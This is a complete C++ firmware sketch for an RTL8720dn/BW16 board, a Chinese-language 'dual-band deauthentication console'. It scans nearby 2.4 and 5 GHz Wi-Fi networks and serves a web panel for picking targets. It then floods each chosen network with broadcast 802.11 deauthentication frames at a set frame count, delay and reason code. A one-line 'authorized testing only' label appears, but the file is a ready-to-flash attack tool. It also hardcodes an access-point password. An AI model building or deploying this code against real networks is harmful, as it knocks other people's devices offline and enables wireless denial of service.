#undef max
#include "vector"
#include "wifi_conf.h"
#include "map"
#include "src/packet-injection/packet-injection.h"
#include "wifi_util.h"
#include "wifi_structures.h"
#include "debug.h"
#include "WiFi.h"
#include "WiFiServer.h"
#include "WiFiClient.h"

void handleRoot(WiFiClient &client);
void handle404(WiFiClient &client);

// LEDs:
//  Red: System usable, Web server active etc.
//  Green: Web Server communication happening
//  Blue: Deauth-Frame being sent

typedef struct {
  String ssid;
  String bssid_str;
  uint8_t bssid[6];
  short rssi;
  uint8_t channel;
} WiFiScanResult;

char *ssid = "RTL8720dn-Deauther";
char *pass = "0123456789";

int current_channel = 1;
std::vector<WiFiScanResult> scan_results;
std::map<int, std::vector<int>> deauth_channels;
std::vector<int> chs_idx;
uint32_t current_ch_idx = 0;
uint32_t sent_frames = 0;

WiFiServer server(80);
uint8_t deauth_bssid[6];
uint16_t deauth_reason = 2;

int frames_per_deauth = 5;
int send_delay = 5;
bool isDeauthing = false;
bool led = true;

rtw_result_t scanResultHandler(rtw_scan_handler_result_t *scan_result) {
  rtw_scan_result_t *record;
  if (scan_result->scan_complete == 0) {
    record = &scan_result->ap_details;
    record->SSID.val[record->SSID.len] = 0;
    WiFiScanResult result;
    result.ssid = String((const char *)record->SSID.val);
    result.channel = record->channel;
    result.rssi = record->signal_strength;
    memcpy(&result.bssid, &record->BSSID, 6);
    char bssid_str[] = "XX:XX:XX:XX:XX:XX";
    snprintf(bssid_str, sizeof(bssid_str), "%02X:%02X:%02X:%02X:%02X:%02X", result.bssid[0], result.bssid[1], result.bssid[2], result.bssid[3], result.bssid[4], result.bssid[5]);
    result.bssid_str = bssid_str;
    scan_results.push_back(result);
  }
  return RTW_SUCCESS;
}

int scanNetworks() {
  DEBUG_SER_PRINT("Scanning WiFi networks (5s)...");
  scan_results.clear();
  if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
    delay(5000);
    DEBUG_SER_PRINT(" done!\n");
    return 0;
  } else {
    DEBUG_SER_PRINT(" failed!\n");
    return 1;
  }
}

String parseRequest(String request) {
  int path_start = request.indexOf(' ');
  if (path_start < 0) return "/";
  path_start += 1;
  int path_end = request.indexOf(' ', path_start);
  if (path_end < 0) return "/";
  return request.substring(path_start, path_end);
}

std::vector<std::pair<String, String>> parsePost(String &request) {
    std::vector<std::pair<String, String>> post_params;

    // Find the start of the body
    int body_start = request.indexOf("\r\n\r\n");
    if (body_start == -1) {
        return post_params; // Return an empty vector if no body found
    }
    body_start += 4;

    // Extract the POST data
    String post_data = request.substring(body_start);

    int start = 0;
    int end = post_data.indexOf('&', start);

    // Loop through the key-value pairs
    while (end != -1) {
        String key_value_pair = post_data.substring(start, end);
        int delimiter_position = key_value_pair.indexOf('=');

        if (delimiter_position != -1) {
            String key = key_value_pair.substring(0, delimiter_position);
            String value = key_value_pair.substring(delimiter_position + 1);
            post_params.push_back({key, value}); // Add the key-value pair to the vector
        }

        start = end + 1;
        end = post_data.indexOf('&', start);
    }

    // Handle the last key-value pair
    String key_value_pair = post_data.substring(start);
    int delimiter_position = key_value_pair.indexOf('=');
    if (delimiter_position != -1) {
        String key = key_value_pair.substring(0, delimiter_position);
        String value = key_value_pair.substring(delimiter_position + 1);
        post_params.push_back({key, value});
    }

    return post_params;
}

String makeResponse(int code, String content_type) {
  String response = "HTTP/1.1 " + String(code) + " OK\n";
  response += "Content-Type: " + content_type + "\n";
  response += "Connection: close\n\n";
  return response;
}

String makeRedirect(String url) {
  String response = "HTTP/1.1 307 Temporary Redirect\n";
  response += "Location: " + url;
  return response;
}

void handleRoot(WiFiClient&client) {
  String response = makeResponse(200, "text/html") + R"ZH(<!DOCTYPE html>
<html lang="zh">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>BW16 双频去认证控制台</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#0a0a12;color:#e8e8f0;font-family:"Microsoft YaHei",sans-serif;padding:14px;max-width:900px;margin:0 auto}
h1{font-size:20px;color:#00d4ff;margin-bottom:4px}
.sub{font-size:12px;color:#8a93a6;margin-bottom:14px}
.card{background:#14141f;border:1px solid #26263a;border-radius:12px;padding:14px;margin-bottom:14px}
.card h2{font-size:15px;color:#00d4ff;margin-bottom:10px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{color:#8a93a6;text-align:left;padding:6px 4px;border-bottom:1px solid #26263a;font-weight:normal}
td{padding:7px 4px;border-bottom:1px solid #1c1c2c}
.bar{height:6px;border-radius:4px;background:#26263a;overflow:hidden;min-width:60px}
.bar i{display:block;height:100%}
.btn{display:inline-block;padding:9px 16px;border:none;border-radius:8px;font-size:14px;font-weight:bold;cursor:pointer;text-decoration:none;margin:4px 6px 0 0}
.b-go{background:#ff4757;color:#fff}
.b-stop{background:#2ed573;color:#000}
.b-blue{background:#00d4ff;color:#000}
.b-gray{background:#26263a;color:#e8e8f0}
.row{display:flex;flex-wrap:wrap;gap:10px;align-items:center;margin-top:10px}
input[type=number]{width:80px;padding:7px;background:#0a0a12;border:1px solid #26263a;border-radius:6px;color:#00d4ff;font-size:14px;text-align:center}
select{padding:7px;background:#0a0a12;border:1px solid #26263a;border-radius:6px;color:#e8e8f0}
.kv{display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid #1c1c2c;font-size:13px}
.kv b{color:#00d4ff}
.tag{font-size:11px;padding:2px 8px;border-radius:10px;background:#26263a;color:#8a93a6}
.note{font-size:11px;color:#8a93a6;margin-top:8px;line-height:1.7}
input[type=checkbox]{width:17px;height:17px;accent-color:#ff4757;cursor:pointer}
</style>
</head>
<body>
<h1>📡 BW16 双频去认证控制台</h1>
<div class="sub">RTL8720dn-Deauther 中文版 · 仅供授权网络测试</div>
)ZH";

  response += "<div class=\"card\"><h2>📊 运行状态</h2>";
  response += "<div class=\"kv\"><span>攻击状态</span><b>" + String(isDeauthing ? "运行中" : "已停止") + "</b></div>";
  response += "<div class=\"kv\"><span>扫描到的网络</span><b>" + String(scan_results.size()) + " 个</b></div>";
  response += "<div class=\"kv\"><span>已发送攻击帧</span><b>" + String(sent_frames) + "</b></div>";
  response += "<div class=\"kv\"><span>每轮每目标帧数</span><b>" + String(frames_per_deauth) + "</b></div>";
  response += "<div class=\"kv\"><span>发送间隔</span><b>" + String(send_delay) + " ms</b></div>";
  response += "<div class=\"kv\"><span>LED 指示灯</span><b>" + String(led ? "开启" : "关闭") + "</b></div>";
  response += "<div class=\"row\"><a class=\"btn b-stop\" href=\"/stop\">⏹ 停止攻击</a><a class=\"btn b-blue\" href=\"/rescan\">🔄 重新扫描</a><a class=\"btn b-gray\" href=\"/\">刷新状态</a><a class=\"btn b-gray\" href=\"/led\">💡 LED 开关</a></div>";
  response += "<div class=\"note\">页面为打开时快照，点“刷新状态”看最新数据；攻击中页面仍可操作、随时可停。</div></div>";

  response += R"ZH(
<form class="card" action="/deauth" method="post">
<h2>🎯 选择目标（可多选）</h2>
<div class="row" style="margin:0 0 10px">
<button type="button" class="btn b-gray" onclick="pick(true)">全选</button>
<button type="button" class="btn b-gray" onclick="pick(false)">清空</button>
<span class="tag" id="cnt">已选 0 个</span>
</div>
<h2 style="color:#ff9f43">5 GHz 网络</h2>
<table><tr><th></th><th>名称</th><th>信道</th><th>BSSID</th><th>信号</th><th></th></tr>
)ZH";

  for (uint32_t i = 0; i < scan_results.size(); i++) {
    if (scan_results[i].channel >= 36) {
      int w = scan_results[i].rssi + 120; if (w < 5) w = 5; if (w > 100) w = 100;
      int cw = scan_results[i].rssi + 130;
      String color = (cw < 50) ? "#ff4757" : (cw < 70) ? "#ff9f43" : "#2ed573";
      String name = (scan_results[i].ssid.length() > 0) ? scan_results[i].ssid : "（隐藏网络）";
      response += "<tr><td><input type=\"checkbox\" name=\"network\" value=\"" + String(i) + "\" onchange=\"cntUpd()\"></td><td>" + name + "</td><td>" + String(scan_results[i].channel) + "</td><td>" + scan_results[i].bssid_str + "</td><td>" + String(scan_results[i].rssi) + "</td><td><div class=\"bar\"><i style=\"width:" + String(w) + "%;background:" + color + "\"></i></div></td></tr>";
    }
  }

  response += R"ZH(
</table>
<h2 style="color:#00d4ff;margin-top:14px">2.4 GHz 网络</h2>
<table><tr><th></th><th>名称</th><th>信道</th><th>BSSID</th><th>信号</th><th></th></tr>
)ZH";

  for (uint32_t i = 0; i < scan_results.size(); i++) {
    if (scan_results[i].channel < 36) {
      int w = scan_results[i].rssi + 120; if (w < 5) w = 5; if (w > 100) w = 100;
      int cw = scan_results[i].rssi + 130;
      String color = (cw < 50) ? "#ff4757" : (cw < 70) ? "#ff9f43" : "#2ed573";
      String name = (scan_results[i].ssid.length() > 0) ? scan_results[i].ssid : "（隐藏网络）";
      response += "<tr><td><input type=\"checkbox\" name=\"network\" value=\"" + String(i) + "\" onchange=\"cntUpd()\"></td><td>" + name + "</td><td>" + String(scan_results[i].channel) + "</td><td>" + scan_results[i].bssid_str + "</td><td>" + String(scan_results[i].rssi) + "</td><td><div class=\"bar\"><i style=\"width:" + String(w) + "%;background:" + color + "\"></i></div></td></tr>";
    }
  }

  response += R"ZH(
</table>
<div class="row">
<label style="font-size:13px">解除原因码
<select name="reason">
<option value="1">1 · 未指定</option>
<option value="2" selected>2 · 先前认证失效</option>
<option value="3">3 · 站点离开</option>
<option value="4">4 · 关联超时</option>
<option value="5">5 · AP 负载过满</option>
<option value="6">6 · 未认证帧</option>
<option value="7">7 · 未关联帧</option>
</select></label>
<button type="submit" class="btn b-go">🔥 开始攻击所选目标</button>
</div>
<div class="note">仅对勾选网络生效；WPA3 / 开启 PMF(802.11w) 的网络不受影响。</div>
</form>
<div class="card">
<h2>⚙️ 参数设置</h2>
<form class="row" action="/setframes" method="post" style="margin:0">
<span style="font-size:13px">每轮每目标帧数</span>
<input type="number" name="frames" min="1" max="100" value=")ZH";
  response += String(frames_per_deauth);
  response += R"ZH("><button class="btn b-blue" type="submit">保存</button></form>
<form class="row" action="/setdelay" method="post">
<span style="font-size:13px">发送间隔 (ms)</span>
<input type="number" name="delay" min="1" max="1000" value=")ZH";
  response += String(send_delay);
  response += R"ZH("><button class="btn b-blue" type="submit">保存</button></form>
<div class="note">帧数越大越猛、间隔越小越快；供电不稳时适当调小。</div>
</div>
<script>
function boxes(){return document.querySelectorAll('input[name="network"]')}
function cntUpd(){var n=0;boxes().forEach(function(b){if(b.checked)n++});document.getElementById('cnt').textContent='已选 '+n+' 个'}
function pick(v){boxes().forEach(function(b){b.checked=v});cntUpd()}
cntUpd();
</script>
</body>
</html>
)ZH";

  client.write(response.c_str());
}void handle404(WiFiClient &client) {
  String response = makeResponse(404, "text/plain");
  response += "Not found!";
  client.write(response.c_str());
}

void setup() {
  pinMode(LED_R, OUTPUT);
  pinMode(LED_G, OUTPUT);
  pinMode(LED_B, OUTPUT);

  DEBUG_SER_INIT();
  WiFi.apbegin(ssid, pass, (char *)String(current_channel).c_str());

  scanNetworks();

#ifdef DEBUG
  for (uint i = 0; i < scan_results.size(); i++) {
    DEBUG_SER_PRINT(scan_results[i].ssid + " ");
    for (int j = 0; j < 6; j++) {
      if (j > 0) DEBUG_SER_PRINT(":");
      DEBUG_SER_PRINT(scan_results[i].bssid[j], HEX);
    }
    DEBUG_SER_PRINT(" " + String(scan_results[i].channel) + " ");
    DEBUG_SER_PRINT(String(scan_results[i].rssi) + "\n");
  }
#endif

  server.begin();

  if (led) {
    digitalWrite(LED_R, HIGH);
  }
}

void loop() {
  WiFiClient client = server.available();
  if (client.connected()) {
    if (led) {
      digitalWrite(LED_G, HIGH);
    }
    String request;
    while (client.available()) {
      request += (char)client.read();
    }
    DEBUG_SER_PRINT(request);
    String path = parseRequest(request);
    DEBUG_SER_PRINT("\nRequested path: " + path + "\n");

    if (path == "/") {
      handleRoot(client);
    } else if (path == "/rescan") {      isDeauthing = false;
      deauth_channels.clear();
      chs_idx.clear();
      current_ch_idx = 0;
      client.write(makeRedirect("/").c_str());
      scanNetworks();
    } else if (path == "/stop") {
      isDeauthing = false;
      deauth_channels.clear();
      chs_idx.clear();
      current_ch_idx = 0;
      client.write(makeRedirect("/").c_str());
    } else if (path == "/led") {
      led = !led;
      if (led) {
        digitalWrite(LED_R, HIGH);
      } else {
        digitalWrite(LED_R, LOW);
        digitalWrite(LED_G, LOW);
        digitalWrite(LED_B, LOW);
      }
      client.write(makeRedirect("/").c_str());    } else if (path == "/deauth") {
      std::vector<std::pair<String, String>> post_data = parsePost(request);
      deauth_channels.clear();
      chs_idx.clear();
      for (auto &param : post_data) {
        if (param.first == "network") {
          int idx = String(param.second).toInt();if (idx < 0 || idx >= (int)scan_results.size()) continue;
          int ch = scan_results[idx].channel;
          deauth_channels[ch].push_back(idx);
          chs_idx.push_back(ch);
        } else if (param.first == "reason") {
          deauth_reason = String(param.second).toInt();
        }
      }
      if (!deauth_channels.empty()) {
        isDeauthing = true;
      }
      client.write(makeRedirect("/").c_str());
    } else if (path == "/setframes") {
      std::vector<std::pair<String, String>> post_data = parsePost(request);
      for (auto &param : post_data) {
        if (param.first == "frames") {
          int frames = String(param.second).toInt();
          frames_per_deauth = frames <= 0 ? 5 : frames;
        }
      }
      client.write(makeRedirect("/").c_str());
    } else if (path == "/setdelay") {
      std::vector<std::pair<String, String>> post_data = parsePost(request);
      for (auto &param : post_data) {
        if (param.first == "delay") {
          int delay = String(param.second).toInt();
          send_delay = delay <= 0 ? 5 : delay;
        }
      }
      client.write(makeRedirect("/").c_str());
    } else if (path == "/stop") {
      deauth_channels.clear();
      chs_idx.clear();
      isDeauthing = false;
      client.write(makeRedirect("/").c_str());
    } else if (path == "/led_enable") {
      led = true;
      digitalWrite(LED_R, HIGH);
      client.write(makeRedirect("/").c_str());
    } else if (path == "/led_disable") {
      led = false;
      digitalWrite(LED_R, LOW);
      digitalWrite(LED_G, LOW);
      digitalWrite(LED_B, LOW);
      client.write(makeRedirect("/").c_str());
    } else if (path == "/refresh") {
      client.write(makeRedirect("/").c_str());
    } else {
      handle404(client);
    }

    client.stop();
    if (led) {
      digitalWrite(LED_G, LOW);
    }
  }
  
  if (isDeauthing && !deauth_channels.empty()) {
    for (auto& group : deauth_channels) {
      int ch = group.first;
      if (ch == chs_idx[current_ch_idx]) {
        wext_set_channel(WLAN0_NAME, ch);

        std::vector<int>& networks = group.second;

        for (int i = 0; i < frames_per_deauth; i++) {
          if (led) {
            digitalWrite(LED_B, HIGH);
          }
          for (int idx : networks) {
            memcpy(deauth_bssid, scan_results[idx].bssid, 6);
            wifi_tx_deauth_frame(deauth_bssid, (void *)"\xFF\xFF\xFF\xFF\xFF\xFF", deauth_reason);
            sent_frames++;
          }
          delay(send_delay);
          if (led) {
            digitalWrite(LED_B, LOW);
          }
        }
      }
    }
    current_ch_idx++;
    if (current_ch_idx >= chs_idx.size()) {
      current_ch_idx=0;
    }
  }

  wext_set_channel(WLAN0_NAME, current_channel);
}
